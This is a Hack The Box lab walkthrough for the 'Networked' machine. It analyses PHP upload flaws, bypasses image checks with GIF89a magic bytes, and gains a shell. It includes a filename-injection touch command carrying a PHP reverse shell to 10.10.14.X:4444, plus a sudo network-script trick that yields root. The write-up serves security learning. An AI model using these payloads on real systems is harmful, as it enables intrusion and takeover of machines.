# HTB  Networked

IP: 10.129.155.198

nmap:

```
PORT    STATE  SERVICE REASON         VERSION
22/tcp  open   ssh     syn-ack ttl 63 OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 22:75:d7:a7:4f:81:a7:af:52:66:e5:27:44:b1:01:5b (RSA)
|   256 2d:63:28:fc:a2:99:c7:d4:35:b9:45:9a:4b:38:f9:c8 (ECDSA)
|_  256 73:cd:a0:5b:84:10:7d:a7:1c:7c:61:1d:f5:54:cf:c4 (ED25519)
80/tcp  open   http    syn-ack ttl 63 Apache httpd 2.4.6 ((CentOS) PHP/5.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) PHP/5.4.16
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
443/tcp closed https   reset ttl 63
```

# Web

![](<images/Pasted image 20261221181207.png>)

the website is a fairly simple one, we can do some fuzzing and see what else we can find

![](<images/Pasted image 20261221181246.png>)

/backup has a backup.tar we can download and see if we can find anything interesting

![](<images/Pasted image 20261221181401.png>)


/uploads on the other hand is just an empty webpage, it might come in play later once we try and get a session

decompressing the backup file we can see its actually a backup of the webserver itself, and we see endpoints our fuzz initially missed

![](<images/Pasted image 20261221181815.png>)


analzing the files inside the backup we can see the 4 glaring vulnerabilities with the code of the website that will allows use execute commands on the box

### upload.php

Vulnerability 1:

```php
//$name = $_SERVER['REMOTE_ADDR'].'-'. $myFile["name"];
    list ($foo,$ext) = getnameUpload($myFile["name"]);
    $validext = array('.jpg', '.png', '.gif', '.jpeg');
    $valid = false;
    foreach ($validext as $vext) {
      if (substr_compare($myFile["name"], $vext, -strlen($vext)) === 0) {
        $valid = true;
      }
    }
```

In upload.php, this check is primitive: it uses substr_compare to confirm only the suffix of the filename matches an allowed image extension, never inspecting what comes before it. So bypass.php.png ends in .png and passes validation. On its own this would be harmless, but combined with the extension-parsing flaw in lib.php (getnameUpload), the embedded .php is carried into the saved filename and the file is ultimately served as executable PHP.


Vulnerability 2:

```php
 $name = str_replace('.','_',$_SERVER['REMOTE_ADDR']).'.'.$ext;

    $success = move_uploaded_file($myFile["tmp_name"], UPLOAD_DIR . $name);
    if (!$success) {
        echo "<p>Unable to save file.</p>";
        exit;
    }
```

This section builds the destination filename from $ext (which getnameUpload has already set to php.png) and writes the file to the uploads directory. Because the .php segment is preserved in the saved name, Apache — configured to hand any filename containing .php to the PHP engine — serves the uploaded file as executable PHP rather than a static image.

### lib.php

Vulnerability 1

```php
function getnameUpload($filename) {
  $pieces = explode('.',$filename);
  $name= array_shift($pieces);
  $name = str_replace('_','.',$name);
  $ext = implode('.',$pieces);
  return array($name,$ext);
}
```

lib.php Vulnerability 1 is the root cause of upload.php Vulnerability 2: getnameUpload treats the extension as every segment following the first dot (implode of the post-shift array) rather than the final segment, so the embedded php is preserved in $ext and carried into the on-disk filename, producing an executable .php.png file.


Vulnerability 2

```php
function check_file_type($file) {
  $mime_type = file_mime_type($file);
  if (strpos($mime_type, 'image/') === 0) {
      return true;
  } else {
      return false;
  }
}
```

check_file_type validates the file by content-sniffing its MIME type and accepting anything beginning with image/. This is bypassed by prepending real image magic bytes (e.g. GIF89a;) to the PHP payload, so the file is reported as image/gif while its tail contains executable PHP.



## Exploit

With all of that in mind now we can craft our payload and get a shell on the box

step 1: first we create our payload, I am using pentestmonkey's php reverse shell, we just have to make sure we have the following string as the first line of our code to bypass the upload criteria

```php
GIF89a;
```

![](<images/Pasted image 20261221190045.png>)

once its uploaded all we have to do is go to /photos.php and that will execute our code and get us a shell

![](<images/Pasted image 20261221190158.png>)


# Privesc

we can check the users directory see if we can find anything interesting

![](<images/Pasted image 20261221190651.png>)

reading the crontab we can see that the user guly is runnign the check_attack.php script every 3 minutes

![](<images/Pasted image 20261221190802.png>)

Vulnerablity:

```php
$path = '/var/www/html/uploads/';
$files = preg_grep('/^([^.])/', scandir($path));

foreach ($files as $key => $value) {
  ...
  list ($name,$ext) = getnameCheck($value);
  $check = check_ip($name,$value);

  if (!($check[0])) {
    ...
    exec("nohup /bin/rm -f $path$value > /dev/null 2>&1 &");   // command injection
    ...
  }
}
```

The script lists the contents of the world-writable uploads directory with scandir() and passes each filename ($value) directly into a shell command via exec(), with no sanitisation or escaping (escapeshellarg/escapeshellcmd are never used). Because the upload functionality lets us choose arbitrary filenames, $value is fully attacker-controlled, and any shell metacharacters it contains are interpreted by the shell rather than treated as part of a filename.


getting this to execute is fairly simple all we have to do is create a file with the name it being our commmand and it will execute every 3 minutes, I use the following script

```bash
touch "; php -r '\$s=fsockopen(\"10.10.14.X\",4444);exec(\"sh -i <&3 >&3 2>&3\");' ;"
```

and after 3 minutes we now control the user guly

![](<images/Pasted image 20261221193124.png>)



with guly now we can run sudo -l and see if we can run sudo with him 

![](<images/Pasted image 20261221193855.png>)

we can read the file and analyze what we can take advantage of

```bash
#!/bin/bash -p
cat > /etc/sysconfig/network-scripts/ifcfg-guly << EoF
DEVICE=guly0
ONBOOT=no
NM_CONTROLLED=no
EoF

regexp="^[a-zA-Z0-9_\ /-]+$"

for var in NAME PROXY_METHOD BROWSER_ONLY BOOTPROTO; do
        echo "interface $var:"
        read x
        while [[ ! $x =~ $regexp ]]; do
                echo "wrong input, try again"
                echo "interface $var:"
                read x
        done
        echo $var=$x >> /etc/sysconfig/network-scripts/ifcfg-guly
done
  
/sbin/ifup guly0
```

and its a fairly simple script, all it does is ask us for 4 different inputs and the vulnerabilty is right on the regexp line:

```bash
regexp="^[a-zA-Z0-9_\ /-]+$"
```

from this list it allows us to add spaces and / to our inputs so all we have to do is run bash from the input and it will drop us back as root

![](<images/Pasted image 20261221194453.png>)

